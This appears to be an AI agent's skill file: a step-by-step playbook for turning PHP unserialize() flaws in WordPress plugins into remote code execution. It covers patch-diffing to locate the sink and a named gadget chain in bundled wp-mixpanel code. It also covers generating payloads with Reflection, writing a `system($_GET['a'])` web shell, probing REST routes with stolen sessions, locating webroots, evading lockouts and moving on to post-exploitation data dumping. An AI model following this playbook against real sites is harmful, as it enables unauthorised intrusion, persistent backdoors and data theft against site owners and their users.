---
name: php-unserialize-rce
aliases: ["反序列化点在哪", "传入参数能不能控", "cookie里塞序列化对象", "找个pop链打反序列化"]
description: "Use when exploiting PHP unserialize() sinks (CWE-502 RCE)."
version: 1.0.0
tags: [php, unserialize, deserialization, pop-chain, cwe-502, wordpress, plugin-cve]
---

# PHP unserialize() → RCE — POP chain engineering

For any PHP target where user-influenced data reaches `unserialize()` / `maybe_unserialize()` (common case: a WordPress plugin CVE with CWE-502 and a role like "Author+" in the advisory). Workflow: **patch-diff to find the sink → hunt a POP gadget in bundled vendor code → generate the payload with PHP itself → validate locally → probe delivery**. Worked example, full recipe: `references/rank-math-cve-2026-81757.md`. Payload generator starter: `templates/gen_payload_reflection.php`.

## 1. Find the exact sink and its entry condition (patch-diff)
1. Fetch patched + vulnerable versions. WordPress plugin history is fully available: `https://downloads.wordpress.org/plugin/<slug>.<version>.zip` (tested: rank-math 1.0.253 / 1.0.276 / 1.0.277 all downloadable).
2. Extract both trees, then `grep -rn "unserialize\s*("` (and `maybe_unserialize(`). Compare call-site lists: **the call that is removed or newly guarded in the patched version is the sink.**
3. Full official diff for GitHub-hosted projects / WP core: `https://github.com/<org>/<repo>/compare/<oldtag>...<newtag>.diff` (no auth; tested `6.8.2...6.8.3`). Filter by `^diff --git` for the interesting files.
4. Read the **guard the patch added** — it states the precondition you must satisfy. E.g. "meta id must belong to the authorized object" ⇒ write/own the referenced object in an earlier request so the check passes, then trigger.
5. Trace the caller chain to a request you can send (REST route / admin-ajax action / save hook) and the required capability (advisory may say "Author+"; map that to what an account you can actually obtain has BEFORE investing).
6. Confirm the gadget classes are shipped & autoloadable on the target (composer `vendor/` shipped inside the plugin counts).

## 2. Hunt the POP gadget
- `grep -rn "function __destruct\|function __wakeup\|function __toString"` across the plugin INCLUDING `vendor/`.
- Target magic methods that reach: file write (`file_put_contents`), callbacks (`call_user_func`), command execution, `unlink`.
- Reusable known-good gadget ships in `wp-media/wp-mixpanel` (bundled by Rank Math and other plugins): `WPMedia_Producers_MixpanelEvents::__destruct → flush() → _persist() → WPMedia_ConsumerStrategies_FileConsumer::persist() → file_put_contents($file, json_encode($batch)."\n", FILE_APPEND|LOCK_EX)`. Exact property layout in the reference file.
- Map the **gating properties**: unserialize restores only the properties present in the payload; everything else keeps class defaults — and some defaults gate execution. Example: `_options['max_batch_size']` default `[]` ⇒ `min(1, 50, null*1) = 0` ⇒ batch size 0 ⇒ nothing written even though the chain "runs clean". Override every gate.

## 3. Generate the payload with PHP itself — never by hand
Hand-assembling serialized strings (Python f-strings etc.) fails on byte-length bookkeeping — a hand-built 393-byte payload died with `unserialize(): Error at offset 234`, while the PHP-generated 1790-byte original worked first try. Always:
1. `require` the real class files (dependency order, parents first);
2. `$obj = (new ReflectionClass('<root class>'))->newInstanceWithoutConstructor();`
3. set props: `(new ReflectionClass('<declaring class>'))->getProperty('_x')->setAccessible(true)->setValue($obj, $v);` — a parent class's **private** prop needs the PARENT's ReflectionClass;
4. `serialize($obj)` → write to file → use those EXACT bytes as the payload.
- Template: `templates/gen_payload_reflection.php` (adapt class names/paths).
- Property key syntax (only needed when hand-inspecting/repairing): private = `\0ClassName\0prop`, protected = `\0*\0prop`.

## 4. Validate locally BEFORE touching the target
Harness with the real class files:
`php -r 'require ...; $o=unserialize(file_get_contents("payload.txt")); echo is_object($o)?get_class($o):"FAIL"; unset($o); clearstatcache(); echo file_exists("/tmp/x") ? file_get_contents("/tmp/x") : "NO FILE";'`
`unset()` fires `__destruct`. Only proceed once the side effect (file write) is observed locally.
- If the gadget writes through `json_encode()`: double quotes get `\"`-escaped. Use single-quoted PHP so the written file still executes: `<?php system($_GET['a']);?>` lands as `["<?php system($_GET['a']);?>"]` — leading `["` is plain HTML output, `<?php` still runs.

## 5. Deliver — probe first, then the real payload
- Test every REST variant separately — on WordPress they differ when "REST is disabled": `POST /wp-json/<ns>/<route>`, `POST /?rest_route=/<ns>/<route>`, `POST /index.php?rest_route=/...` (nginx 404 vs app-level redirect/fallback vs pass-through). **Retest with an authenticated cookie** — many "disable REST" setups only block unauthenticated callers.
- Deliver a MARKER write first (e.g. a `.txt` through the gadget), fetch it over HTTP to confirm, then deliver the shell payload and verify `?a=id`.
- Check whether the sink flow itself re-reads the written value (a response that lists/loads the metas) — write + trigger can be a single request.
- If the intended entry is dead (REST fully blocked), hunt sibling entries on the same sink (AJAX registrations in the same class, `save_post`/meta-save paths) — patches touch every entry they must protect; comments like "callers (e.g. AJAX handlers)" in the fix are hints to go look.

## Pitfalls
- Hand-built serialization = invisible, fatal byte-count corruption. PHP-generate + validate.
- Gating defaults (see §2); a property expecting an object (like `_consumer`) must receive an object, not an array.
- `__PHP_Incomplete_Class` if the gadget class isn't loadable on target — verify it ships in the package you analyzed.
- Login lockouts: if the entry sits behind a login, budget failed attempts; some WP sites have **site-wide** lockouts (see `pentest-execution` login discipline). Reuse a cookie jar, never re-login spam; retry loops must probe-for-lock and exit.
- BT-panel hosts: webroot pattern `/www/wwwroot/<domain>/wp-content/uploads/YYYY/MM/<file>.php` (derive from an existing upload's URL + server error leaks).
- After the shell lands: verify once (`?a=id`), then move straight to post-ex dump — don't leave noise.
